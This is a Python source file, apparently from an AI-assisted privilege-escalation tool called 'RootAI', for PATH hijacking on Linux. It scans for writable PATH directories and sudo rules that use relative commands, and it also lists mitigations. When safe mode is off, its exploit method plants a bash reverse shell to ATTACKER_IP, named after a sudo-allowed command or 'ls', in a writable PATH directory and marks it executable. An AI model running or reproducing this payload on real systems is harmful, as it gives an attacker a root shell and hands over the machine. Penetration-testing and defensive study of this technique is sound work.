"""
PATH Hijacking Module for RootAI
Technique #5: PATH environment manipulation attacks
"""

from modules.linux.base import LinuxModule
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any, List
import os

class PathHijack(LinuxModule):
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        super().__init__(logger, executor, validator, config, module_name, technique_id,
                        "Check for PATH hijacking opportunities")
        
        self.current_path = ""
        self.writable_dirs = []
        self.sudo_commands = []  # Commands user can run via sudo
        
    def check(self) -> bool:
        """Check PATH environment for hijacking opportunities"""
        self.logger.info("[PATH] 🔍 Analyzing PATH environment...")
        
        # Get current PATH
        result = self.executor.run_command("echo $PATH")
        if not result.get('stdout'):
            self.logger.info("[PATH] Could not retrieve PATH")
            return False
            
        self.current_path = result['stdout'].strip()
        path_dirs = [d for d in self.current_path.split(':') if d]
        
        if not path_dirs:
            self.logger.info("[PATH] Empty PATH")
            return False
            
        self.logger.info(f"[PATH] Current PATH: {self.current_path}")
        
        # Check each directory
        self.writable_dirs = []
        for directory in path_dirs:
            if not directory or not os.path.isdir(directory):
                continue
                
            # Check if writable
            cmd = f"test -w '{directory}' && echo 'writable'"
            result = self.executor.run_command(cmd, shell=True)
            
            if result.get('stdout') and 'writable' in result['stdout']:
                self.writable_dirs.append(directory)
        
        # Check for sudo commands that don't use full paths
        self._check_sudo_commands()
        
        return len(self.writable_dirs) > 0
    
    def _check_sudo_commands(self) -> None:
        """Check sudo privileges for relative path commands"""
        result = self.executor.run_command("sudo -l 2>/dev/null", shell=True, sudo=True)
        if result.get('stdout'):
            output = result['stdout']
            # Look for commands without absolute paths
            for line in output.split('\n'):
                if 'NOPASSWD:' in line or '(ALL)' in line:
                    # Extract command
                    parts = line.split()
                    for part in parts:
                        if '/' not in part and part not in ['ALL', 'NOPASSWD:', '(ALL)', 'SETENV:']:
                            if len(part) > 1 and not part.startswith('('):
                                self.sudo_commands.append(part)
    
    def analyze(self) -> Dict[str, Any]:
        """Analyze PATH hijacking potential"""
        if not self.writable_dirs and not self.sudo_commands:
            return {'exploitable': []}
        
        self.logger.info("[PATH] 🔬 Analyzing hijacking potential...")
        
        exploitable = []
        
        # Check writable PATH directories
        for directory in self.writable_dirs:
            # Check directory position in PATH
            path_list = self.current_path.split(':')
            dir_index = path_list.index(directory) if directory in path_list else -1
            
            # Earlier directories are more dangerous
            severity = 'high' if dir_index < 3 else 'medium'
            
            finding = {
                'type': 'writable_path_dir',
                'directory': directory,
                'position': dir_index,
                'severity': severity,
                'description': f'Writable directory in PATH at position {dir_index}',
                'exploit': f'Place malicious executable in {directory}',
                'confidence': 'medium'
            }
            exploitable.append(finding)
            
            self.logger.warning(f"[PATH] ⚠️  {severity.upper()}: Writable PATH directory: {directory}")
        
        # Check sudo commands vulnerable to PATH hijacking
        for command in self.sudo_commands:
            finding = {
                'type': 'sudo_path_hijack',
                'command': command,
                'severity': 'critical',
                'description': f'Can run "{command}" via sudo without absolute path',
                'exploit': f'Hijack {command} in writable PATH directory',
                'confidence': 'high'
            }
            exploitable.append(finding)
            self.logger.critical(f"[PATH] 🚨 CRITICAL: Sudo command '{command}' vulnerable to PATH hijacking")
        
        return {
            'exploitable_findings': exploitable,
            'writable_dirs_count': len(self.writable_dirs),
            'sudo_commands': self.sudo_commands,
            'ai_context': self._generate_ai_context(exploitable)
        }
    
    def _generate_ai_context(self, exploitable: List[Dict[str, Any]]) -> str:
        """Generate context for AI advisor"""
        context = "PATH HIJACKING ANALYSIS:\n"
        context += f"PATH: {self.current_path}\n"
        context += f"Writable directories in PATH: {len(self.writable_dirs)}\n"
        context += f"Sudo commands without absolute paths: {len(self.sudo_commands)}\n\n"
        
        if exploitable:
            context += "VULNERABILITIES:\n"
            for exp in exploitable:
                context += f"- {exp['type']}: {exp['description']} (Severity: {exp['severity']})\n"
        
        context += "\nEXPLOITATION:\n"
        context += "1. Place malicious executable in writable PATH directory\n"
        context += "2. Name it after common command (ls, cat, etc.)\n"
        context += "3. Wait for privileged user to execute it\n"
        
        return context

    def recommend(self, findings: Dict[str, Any]) -> str:
        """
        Provide recommendations for mitigating risks found by this module.
        """
        if not findings or not findings.get("exploitable"):
            return "No specific recommendations. No PATH hijacking opportunities found."

        recommendations = ["To mitigate PATH hijacking vulnerabilities:"]
        for finding in findings["exploitable"]:
            if finding['type'] == "writable_path_dir":
                recommendations.append(f"- Restrict write permissions on the directory '{finding['directory']}' in the PATH. Ensure only trusted users can write to directories in the PATH.")
            elif finding['type'] == "sudo_path_hijack":
                recommendations.append(f"- For sudo command '{finding['command']}', always use its absolute path in the sudoers file (e.g., `/usr/bin/{finding['command']}`). Avoid relative paths for sudo commands.")
        
        recommendations.append("- Ensure that user PATH environments are configured securely and do not contain unnecessary or writable directories.")
        recommendations.append("- Educate users about the risks of executing commands without absolute paths, especially when using sudo.")
        
        return "\n".join(recommendations)

    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit PATH hijacking if safe_mode is false."""
        if self.config.get('safe_mode', True):
            self.logger.info("[PATH] Skipping automated exploitation: safe_mode is enabled.")
            return {'exploited': False, 'details': 'Safe mode is enabled.'}

        self.logger.info("[PATH] 🚀 Attempting to exploit PATH hijacking...")
        
        exploitation_results = []
        findings = self.analyze().get('exploitable', [])
        
        # Prioritize sudo path hijack findings
        sudo_hijack_findings = [f for f in findings if f['type'] == 'sudo_path_hijack']
        other_hijack_findings = [f for f in findings if f['type'] == 'writable_path_dir']
        
        # Combine, prioritizing sudo ones
        all_findings = sudo_hijack_findings + other_hijack_findings

        for finding in all_findings:
            exploit_type = finding['type']
            target_command = finding.get('command') # For sudo_path_hijack
            target_directory = finding.get('directory') # For writable_path_dir

            if exploit_type == 'sudo_path_hijack' and target_command and self.writable_dirs:
                # Choose the first writable directory in PATH for simplicity
                exploit_dir = self.writable_dirs[0]
                malicious_file_path = os.path.join(exploit_dir, target_command)
                
                self.logger.info(f"[PATH] Attempting to hijack sudo command '{target_command}' in '{exploit_dir}'")
                
                # Create a simple reverse shell payload
                payload = "#!/bin/bash\nbash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1"
                
                # Write the malicious file
                write_cmd = f"echo -e \"{payload}\" > {malicious_file_path}"
                chmod_cmd = f"chmod +x {malicious_file_path}"
                
                self.logger.warning(f"[PATH] Executing: {write_cmd}")
                write_result = self.executor.run_command(write_cmd, shell=True, sudo=True)
                
                if write_result.get('returncode') == 0:
                    self.logger.warning(f"[PATH] Executing: {chmod_cmd}")
                    chmod_result = self.executor.run_command(chmod_cmd, shell=True, sudo=True)
                    if chmod_result.get('returncode') == 0:
                        self.logger.critical(f"[PATH] 🎉 Successfully placed malicious executable for '{target_command}' in '{exploit_dir}'. Waiting for execution by root.")
                        exploitation_results.append({'type': exploit_type, 'command': target_command, 'directory': exploit_dir, 'success': True, 'output': write_result.get('stdout')})
                    else:
                        self.logger.error(f"[PATH] ❌ Failed to make malicious file executable. Stderr: {chmod_result.get('stderr')}")
                        exploitation_results.append({'type': exploit_type, 'command': target_command, 'directory': exploit_dir, 'success': False, 'error': chmod_result.get('stderr')})
                else:
                    self.logger.error(f"[PATH] ❌ Failed to write malicious file. Stderr: {write_result.get('stderr')}")
                    exploitation_results.append({'type': exploit_type, 'command': target_command, 'directory': exploit_dir, 'success': False, 'error': write_result.get('stderr')})
            
            elif exploit_type == 'writable_path_dir' and target_directory:
                # For general writable PATH dirs, we can place a common command like 'ls'
                # This is less direct than sudo hijack but still a vulnerability
                malicious_file_path = os.path.join(target_directory, "ls") # Example: hijack 'ls'
                
                self.logger.info(f"[PATH] Attempting to place malicious 'ls' in writable PATH directory '{target_directory}'")
                
                payload = "#!/bin/bash\nbash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1"
                
                write_cmd = f"echo -e \"{payload}\" > {malicious_file_path}"
                chmod_cmd = f"chmod +x {malicious_file_path}"
                
                self.logger.warning(f"[PATH] Executing: {write_cmd}")
                write_result = self.executor.run_command(write_cmd, shell=True, sudo=True)
                
                if write_result.get('returncode') == 0:
                    self.logger.warning(f"[PATH] Executing: {chmod_cmd}")
                    chmod_result = self.executor.run_command(chmod_cmd, shell=True, sudo=True)
                    if chmod_result.get('returncode') == 0:
                        self.logger.critical(f"[PATH] 🎉 Successfully placed malicious 'ls' in '{target_directory}'. Waiting for execution.")
                        exploitation_results.append({'type': exploit_type, 'command': 'ls', 'directory': target_directory, 'success': True, 'output': write_result.get('stdout')})
                    else:
                        self.logger.error(f"[PATH] ❌ Failed to make malicious file executable. Stderr: {chmod_result.get('stderr')}")
                        exploitation_results.append({'type': exploit_type, 'command': 'ls', 'directory': target_directory, 'success': False, 'error': chmod_result.get('stderr')})
                else:
                    self.logger.error(f"[PATH] ❌ Failed to write malicious file. Stderr: {write_result.get('stderr')}")
                    exploitation_results.append({'type': exploit_type, 'command': 'ls', 'directory': target_directory, 'success': False, 'error': write_result.get('stderr')})

        return {'exploited': any(res['success'] for res in exploitation_results), 'details': exploitation_results}